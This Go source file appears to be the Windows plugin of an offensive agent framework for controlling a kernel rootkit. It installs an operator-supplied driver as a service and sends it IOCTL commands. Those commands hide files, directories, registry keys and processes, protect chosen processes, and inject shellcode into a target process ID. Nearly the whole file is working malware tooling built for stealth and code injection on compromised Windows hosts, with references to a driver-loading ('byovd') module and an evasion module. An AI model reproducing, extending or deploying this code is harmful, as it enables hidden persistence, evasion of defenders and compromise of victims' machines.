//go:build windows
// +build windows

package main

// Windows implementation of the kernel rootkit plugin tasks. The agent never
// bundles a driver: rootkit_load installs an operator-supplied .sys through
// the SCM and opens its control device \\.\SovereignRootkit. Every other task
// issues one IOCTL defined in driver/rootkit/public.h:
//
//	0x222400 RK_IOCTL_STATUS   -> RK_STATUS_RESPONSE
//	0x222404 RK_IOCTL_HIDE     <- RK_HIDE_REQUEST (kind, remove, target)
//	0x222408 RK_IOCTL_PROTECT  <- RK_PROTECT_REQUEST (remove, image name)
//	0x22240C RK_IOCTL_INJECT   <- RK_INJECT_REQUEST (pid, shellcode)
//	0x222410 RK_IOCTL_CLEAR    -> clear every list (used before unload)
//
// Real Win32 errors are returned: device absent, service missing, access denied
// or elevation required are never reported as success. This code can only be
// validated on a test VM with driver test signing enabled.

import (
	"encoding/json"
	"fmt"
	"os"
	"strings"
	"syscall"
	"time"
	"unsafe"
)

var (
	rkKernel32             = syscall.NewLazyDLL("kernel32.dll")
	rkCreateFileW          = rkKernel32.NewProc("CreateFileW")
	rkDeviceIoControl      = rkKernel32.NewProc("DeviceIoControl")
	rkCloseHandle          = rkKernel32.NewProc("CloseHandle")
	rkAdvapi32             = syscall.NewLazyDLL("advapi32.dll")
	rkOpenSCManagerW       = rkAdvapi32.NewProc("OpenSCManagerW")
	rkCreateServiceW       = rkAdvapi32.NewProc("CreateServiceW")
	rkOpenServiceW         = rkAdvapi32.NewProc("OpenServiceW")
	rkStartServiceW        = rkAdvapi32.NewProc("StartServiceW")
	rkControlService       = rkAdvapi32.NewProc("ControlService")
	rkDeleteService        = rkAdvapi32.NewProc("DeleteService")
	rkQueryServiceStatusEx = rkAdvapi32.NewProc("QueryServiceStatusEx")
	rkCloseServiceHandle   = rkAdvapi32.NewProc("CloseServiceHandle")
)

const (
	rkIoctlStatus  = 0x222400
	rkIoctlHide    = 0x222404
	rkIoctlProtect = 0x222408
	rkIoctlInject  = 0x22240C
	rkIoctlClear   = 0x222410

	rkKindFile     = 1
	rkKindDir      = 2
	rkKindRegKey   = 3
	rkKindRegValue = 4
	rkKindProcess  = 5

	rkInvalidHandle = ^uintptr(0)

	rkSCManagerConnect       = 0x0001
	rkSCManagerCreateService = 0x0002
	rkServiceAllAccess       = 0xF01FF
	rkServiceKernelDriver    = 1
	rkServiceDemandStart     = 3
	rkServiceErrorIgnore     = 0
	rkServiceControlStop     = 0x00000001
	rkServiceStopped         = 0x00000001
	rkServiceStartPending    = 0x00000002
	rkServiceStopPending     = 0x00000003
	rkServiceRunning         = 0x00000004
	rkServiceContinuePend    = 0x00000005
	rkServicePausePending    = 0x00000006
	rkServicePaused          = 0x00000007
)

type rkServiceStatusProcess struct {
	ServiceType             uint32
	CurrentState            uint32
	ControlsAccepted        uint32
	Win32ExitCode           uint32
	ServiceSpecificExitCode uint32
	CheckPoint              uint32
	WaitHint                uint32
	ProcessID               uint32
	ServiceFlags            uint32
}

type rkStatusResponse struct {
	Version          uint32
	HideFileCount    uint32
	HideRegCount     uint32
	HideProcessCount uint32
	ProtectCount     uint32
	Flags            uint32
	ActiveSessions   uint32
	Reserved         uint32
}

// rkOpenDevice opens the rootkit control device for read/write IOCTLs.
func rkOpenDevice() (uintptr, error) {
	devPtr, err := syscall.UTF16PtrFromString(rootkitDefaultDevicePath)
	if err != nil {
		return 0, fmt.Errorf("rootkit: invalid device path: %v", err)
	}
	h, _, openErr := rkCreateFileW.Call(
		uintptr(unsafe.Pointer(devPtr)), 0xC0000000, 0x00000003, 0, 3, 0, 0,
	)
	if h == rkInvalidHandle || h == 0 {
		return 0, fmt.Errorf("rootkit: device %s is not available: %v (driver not loaded?)", rootkitDefaultDevicePath, openErr)
	}
	return h, nil
}

func rkClose(h uintptr) { rkCloseHandle.Call(h) }

// rkRkIoctl issues one IOCTL; input may be nil. outLen is the output buffer
// size, always at least 1 byte so the driver can return at least a status.
func rkIoctl(h uintptr, code uint32, input []byte, outLen int) ([]byte, error) {
	if outLen < 1 {
		outLen = 1
	}
	out := make([]byte, outLen)
	var inPtr uintptr
	if len(input) > 0 {
		inPtr = uintptr(unsafe.Pointer(&input[0]))
	}
	var returned uint32
	r, _, ioErr := rkDeviceIoControl.Call(
		h, uintptr(code), inPtr, uintptr(len(input)),
		uintptr(unsafe.Pointer(&out[0])), uintptr(outLen),
		uintptr(unsafe.Pointer(&returned)), 0,
	)
	if r == 0 {
		return nil, fmt.Errorf("rootkit: DeviceIoControl(0x%06X) failed: %v", code, ioErr)
	}
	if int(returned) > len(out) {
		returned = uint32(len(out))
	}
	return out[:returned], nil
}

func rkStatusJSON(h uintptr) (string, error) {
	raw, err := rkIoctl(h, rkIoctlStatus, nil, int(unsafe.Sizeof(rkStatusResponse{})))
	if err != nil {
		return "", err
	}
	if len(raw) < int(unsafe.Sizeof(rkStatusResponse{})) {
		return "", fmt.Errorf("rootkit_status: short status response (%d bytes)", len(raw))
	}
	st := (*rkStatusResponse)(unsafe.Pointer(&raw[0]))
	res := struct {
		Device        string `json:"device"`
		Version       uint32 `json:"version"`
		HideFiles     uint32 `json:"hide_files"`
		HideRegistry  uint32 `json:"hide_registry"`
		HideProcesses uint32 `json:"hide_processes"`
		Protected     uint32 `json:"protected"`
		Flags         uint32 `json:"flags"`
	}{rootkitDefaultDevicePath, st.Version, st.HideFileCount, st.HideRegCount, st.HideProcessCount, st.ProtectCount, st.Flags}
	b, merr := json.Marshal(res)
	if merr != nil {
		return "", fmt.Errorf("rootkit_status: encode: %v", merr)
	}
	return string(b), nil
}

// rootkitLoad installs the operator-supplied driver service, starts it and
// queries its status through the control device. On a failed StartService the
// service created here is deleted so a retry does not hit ERROR_SERVICE_EXISTS.
func rootkitLoad(driverPath, service string) (string, error) {
	if fi, serr := os.Stat(driverPath); serr != nil || fi.IsDir() || fi.Size() == 0 {
		if serr != nil {
			return "", fmt.Errorf("rootkit_load: driver not accessible: %v", serr)
		}
		return "", fmt.Errorf("rootkit_load: driver file is not a usable image")
	}
	// Install through the same SCM primitives byovd_load uses. The operator
	// supplies both the .sys path and the service name; the agent bundles no
	// driver bytes.
	if _, startErr := rkInstallAndStart(driverPath, service); startErr != nil {
		return "", fmt.Errorf("rootkit_load: %v", startErr)
	}
	h, oerr := rkOpenDevice()
	if oerr != nil {
		return "", fmt.Errorf("%v (service %q reported started; device creation may have failed inside DriverEntry)", oerr, service)
	}
	defer rkClose(h)
	status, serr := rkStatusJSON(h)
	if serr != nil {
		return "", serr
	}
	return fmt.Sprintf("rootkit_load: service %q started (%s); status=%s", service, driverPath, status), nil
}

// rootkitUnload clears the driver's lists (best effort), closes the device,
// then stops and deletes the service.
func rootkitUnload(service string) (string, error) {
	cleared := "no device open"
	if h, err := rkOpenDevice(); err == nil {
		if _, cerr := rkIoctl(h, rkIoctlClear, nil, 1); cerr != nil {
			cleared = "clear lists failed: " + cerr.Error()
		} else {
			cleared = "hide/protect lists cleared"
		}
		rkClose(h)
	}
	out, uerr := rkStopAndDeleteService(service)
	if uerr != nil {
		return "", fmt.Errorf("rootkit_unload: %v (%s)", uerr, cleared)
	}
	return fmt.Sprintf("rootkit_unload: %s; %s", cleared, out), nil
}

func rootkitStatus() (string, error) {
	h, err := rkOpenDevice()
	if err != nil {
		// Report the service state too so "driver not loaded" is actionable.
		if st, serr := rkServiceState(serviceNameOr(rootkitDefaultServiceName)); serr == nil {
			return "", fmt.Errorf("%v (service %q state: %s)", err, rootkitDefaultServiceName, st)
		}
		return "", err
	}
	defer rkClose(h)
	return rkStatusJSON(h)
}

// rootkitHideChange sends RK_IOCTL_HIDE with a UTF-16 target. kind is one of
// file/dir/regkey/regvalue/process, already validated by the command parser.
func rootkitHideChange(add bool, kind, target string) (string, error) {
	kindCode := map[string]uint32{
		"file": rkKindFile, "dir": rkKindDir, "regkey": rkKindRegKey,
		"regvalue": rkKindRegValue, "process": rkKindProcess,
	}[kind]
	if kindCode == 0 {
		return "", fmt.Errorf("rootkit: unsupported kind %q", kind)
	}
	units, uerr := syscall.UTF16FromString(target)
	if uerr != nil {
		return "", fmt.Errorf("rootkit: invalid target: %v", uerr)
	}
	if len(units)-1 > rootkitMaxTargetLen {
		return "", fmt.Errorf("rootkit: target is too long")
	}
	// Layout: Kind(4) Remove(4) TargetLength(4) then WCHAR target (fixed 512).
	type hideRequest struct {
		Kind         uint32
		Remove       uint32
		TargetLength uint32
		Target       [rootkitMaxTargetLen + 1]uint16
	}
	req := hideRequest{Kind: kindCode, TargetLength: uint32(len(units) - 1)}
	if !add {
		req.Remove = 1
	}
	copy(req.Target[:], units)
	buf := unsafe.Slice((*byte)(unsafe.Pointer(&req)), int(unsafe.Sizeof(req)))
	h, oerr := rkOpenDevice()
	if oerr != nil {
		return "", oerr
	}
	defer rkClose(h)
	if _, cerr := rkIoctl(h, rkIoctlHide, buf, 4); cerr != nil {
		return "", fmt.Errorf("rootkit_hide(%s): %v", kind, cerr)
	}
	action := "added to"
	if !add {
		action = "removed from"
	}
	return fmt.Sprintf("rootkit_hide: %s %s %s list", target, action, kind), nil
}

// rootkitProtectChange sends RK_IOCTL_PROTECT with a UTF-16 image name.
func rootkitProtectChange(protect bool, name string) (string, error) {
	units, uerr := syscall.UTF16FromString(name)
	if uerr != nil {
		return "", fmt.Errorf("rootkit_protect: invalid image name: %v", uerr)
	}
	if len(units)-1 > 260 {
		return "", fmt.Errorf("rootkit_protect: image name is too long")
	}
	type protectRequest struct {
		Remove     uint32
		NameLength uint32
		Name       [260]uint16
	}
	req := protectRequest{NameLength: uint32(len(units) - 1)}
	if !protect {
		req.Remove = 1
	}
	copy(req.Name[:], units)
	buf := unsafe.Slice((*byte)(unsafe.Pointer(&req)), int(unsafe.Sizeof(req)))
	h, oerr := rkOpenDevice()
	if oerr != nil {
		return "", oerr
	}
	defer rkClose(h)
	if _, cerr := rkIoctl(h, rkIoctlProtect, buf, 4); cerr != nil {
		return "", fmt.Errorf("rootkit_protect: %v", cerr)
	}
	action := "protected"
	if !protect {
		action = "unprotected"
	}
	return fmt.Sprintf("rootkit_protect: image %q %s", name, action), nil
}

// rootkitInject sends RK_IOCTL_INJECT: pid + shellcode in one buffered input.
func rootkitInject(pid uint32, shellcode []byte) (string, error) {
	if len(shellcode) == 0 || len(shellcode) > rootkitMaxShellcode {
		return "", fmt.Errorf("rootkit_inject: shellcode size must be 1..%d", rootkitMaxShellcode)
	}
	type injectRequest struct {
		Pid           uint32
		ShellcodeSize uint32
	}
	hdr := injectRequest{Pid: pid, ShellcodeSize: uint32(len(shellcode))}
	buf := make([]byte, int(unsafe.Sizeof(hdr))+len(shellcode))
	copy(buf, unsafe.Slice((*byte)(unsafe.Pointer(&hdr)), int(unsafe.Sizeof(hdr))))
	copy(buf[int(unsafe.Sizeof(hdr)):], shellcode)
	h, oerr := rkOpenDevice()
	if oerr != nil {
		return "", oerr
	}
	defer rkClose(h)
	if _, cerr := rkIoctl(h, rkIoctlInject, buf, 8); cerr != nil {
		return "", fmt.Errorf("rootkit_inject: %v", cerr)
	}
	return fmt.Sprintf("rootkit_inject: driver accepted %d shellcode byte(s) for pid %d", len(shellcode), pid), nil
}

// rkServiceStateName formats a Win32 SERVICE_STATUS_PROCESS state code without
// coupling kernel_rootkit to the optional sysadmin module.
func rkServiceStateName(state uint32) string {
	switch state {
	case rkServiceStopped:
		return "stopped"
	case rkServiceStartPending:
		return "start_pending"
	case rkServiceStopPending:
		return "stop_pending"
	case rkServiceRunning:
		return "running"
	case rkServiceContinuePend:
		return "continue_pending"
	case rkServicePausePending:
		return "pause_pending"
	case rkServicePaused:
		return "paused"
	}
	return fmt.Sprintf("state_%d", state)
}

// rkStopAndDeleteService stops (when running) and deletes one kernel driver
// service via the SCM without coupling kernel_rootkit to the evasion module.
func rkStopAndDeleteService(name string) (string, error) {
	machine, _ := syscall.UTF16PtrFromString("")
	db, _ := syscall.UTF16PtrFromString("ServicesActive")
	scm, _, scmErr := rkOpenSCManagerW.Call(
		uintptr(unsafe.Pointer(machine)), uintptr(unsafe.Pointer(db)), uintptr(rkSCManagerConnect),
	)
	if scm == 0 {
		return "", fmt.Errorf("OpenSCManager failed: %v (elevation required)", scmErr)
	}
	defer rkCloseServiceHandle.Call(scm)

	namePtr, err := syscall.UTF16PtrFromString(name)
	if err != nil {
		return "", fmt.Errorf("invalid service name")
	}
	svc, _, svcErr := rkOpenServiceW.Call(scm, uintptr(unsafe.Pointer(namePtr)), uintptr(rkServiceAllAccess))
	if svc == 0 {
		if errno, ok := svcErr.(syscall.Errno); ok && errno == 1060 {
			return "", fmt.Errorf("service %q does not exist", name)
		}
		return "", fmt.Errorf("OpenService(%s): %v", name, svcErr)
	}
	defer rkCloseServiceHandle.Call(svc)

	var st rkServiceStatusProcess
	var needed uint32
	qr, _, _ := rkQueryServiceStatusEx.Call(svc, 0, uintptr(unsafe.Pointer(&st)), unsafe.Sizeof(st), uintptr(unsafe.Pointer(&needed)))
	wasRunning := qr != 0 && st.CurrentState != rkServiceStopped && st.CurrentState != rkServiceStopPending
	if wasRunning {
		var ctl rkServiceStatusProcess
		r, _, ctlErr := rkControlService.Call(svc, rkServiceControlStop, uintptr(unsafe.Pointer(&ctl)))
		if r == 0 {
			if errno, ok := ctlErr.(syscall.Errno); !ok || errno != 1062 { // 1062 = not active
				return "", fmt.Errorf("ControlService(%s, STOP) failed: %v", name, ctlErr)
			}
		}
		for i := 0; i < 50; i++ {
			var probe rkServiceStatusProcess
			var n uint32
			ok, _, _ := rkQueryServiceStatusEx.Call(svc, 0, uintptr(unsafe.Pointer(&probe)), unsafe.Sizeof(probe), uintptr(unsafe.Pointer(&n)))
			if ok == 0 || probe.CurrentState == rkServiceStopped {
				break
			}
			time.Sleep(100 * time.Millisecond)
		}
	}
	dr, _, delErr := rkDeleteService.Call(svc)
	if dr == 0 {
		if errno, ok := delErr.(syscall.Errno); ok && errno == 1072 { // marked for delete
			return fmt.Sprintf("service %q already marked for delete", name), nil
		}
		return "", fmt.Errorf("DeleteService(%s) failed: %v", name, delErr)
	}
	return fmt.Sprintf("service %q stopped=%t and deleted", name, wasRunning), nil
}

// rkServiceState returns a human-readable SCM state for one service name.
func rkServiceState(name string) (string, error) {
	machine, _ := syscall.UTF16PtrFromString("")
	db, _ := syscall.UTF16PtrFromString("ServicesActive")
	scm, _, scmErr := rkOpenSCManagerW.Call(uintptr(unsafe.Pointer(machine)), uintptr(unsafe.Pointer(db)), uintptr(rkSCManagerConnect))
	if scm == 0 {
		return "", fmt.Errorf("OpenSCManager: %v", scmErr)
	}
	defer rkCloseServiceHandle.Call(scm)
	namePtr, _ := syscall.UTF16PtrFromString(name)
	svc, _, svcErr := rkOpenServiceW.Call(scm, uintptr(unsafe.Pointer(namePtr)), uintptr(rkServiceAllAccess))
	if svc == 0 {
		return "", fmt.Errorf("service %q: %v", name, svcErr)
	}
	defer rkCloseServiceHandle.Call(svc)
	var st rkServiceStatusProcess
	var needed uint32
	ok, _, qerr := rkQueryServiceStatusEx.Call(svc, 0, uintptr(unsafe.Pointer(&st)), unsafe.Sizeof(st), uintptr(unsafe.Pointer(&needed)))
	if ok == 0 {
		return "", fmt.Errorf("QueryServiceStatusEx: %v", qerr)
	}
	return rkServiceStateName(st.CurrentState), nil
}

func serviceNameOr(name string) string {
	if strings.TrimSpace(name) == "" {
		return rootkitDefaultServiceName
	}
	return name
}

// rkInstallAndStart creates (or opens) a demand-start kernel driver service
// pointing at driverPath and starts it. It mirrors byovdLoadDriver but with an
// operator-chosen service name and no default-name assumption.
func rkInstallAndStart(driverPath, service string) (bool, error) {
	machine, _ := syscall.UTF16PtrFromString("")
	db, _ := syscall.UTF16PtrFromString("ServicesActive")
	scm, _, scmErr := rkOpenSCManagerW.Call(uintptr(unsafe.Pointer(machine)), uintptr(unsafe.Pointer(db)), uintptr(rkSCManagerCreateService))
	if scm == 0 {
		return false, fmt.Errorf("OpenSCManager failed: %v (elevation required)", scmErr)
	}
	defer rkCloseServiceHandle.Call(scm)
	namePtr, _ := syscall.UTF16PtrFromString(service)
	dispPtr, _ := syscall.UTF16PtrFromString(service)
	binPtr, _ := syscall.UTF16PtrFromString(`\??\` + driverPath)
	svc, _, _ := rkCreateServiceW.Call(
		scm,
		uintptr(unsafe.Pointer(namePtr)),
		uintptr(unsafe.Pointer(dispPtr)),
		uintptr(rkServiceAllAccess),
		uintptr(rkServiceKernelDriver),
		uintptr(rkServiceDemandStart),
		uintptr(rkServiceErrorIgnore),
		uintptr(unsafe.Pointer(binPtr)),
		0, 0, 0, 0, 0,
	)
	if svc == 0 {
		svc, _, _ = rkOpenServiceW.Call(scm, uintptr(unsafe.Pointer(namePtr)), uintptr(rkServiceAllAccess))
		if svc == 0 {
			return false, fmt.Errorf("CreateService/OpenService(%s) failed", service)
		}
	}
	defer rkCloseServiceHandle.Call(svc)
	ret, _, startErr := rkStartServiceW.Call(svc, 0, 0)
	if ret == 0 {
		if errno, ok := startErr.(syscall.Errno); ok && errno == 1056 { // already running
			return true, nil
		}
		// Remove the service created for this call so a retry works.
		rkDeleteService.Call(svc)
		return false, fmt.Errorf("StartService(%s) failed: %v (driver must be signed for this host)", service, startErr)
	}
	return true, nil
}
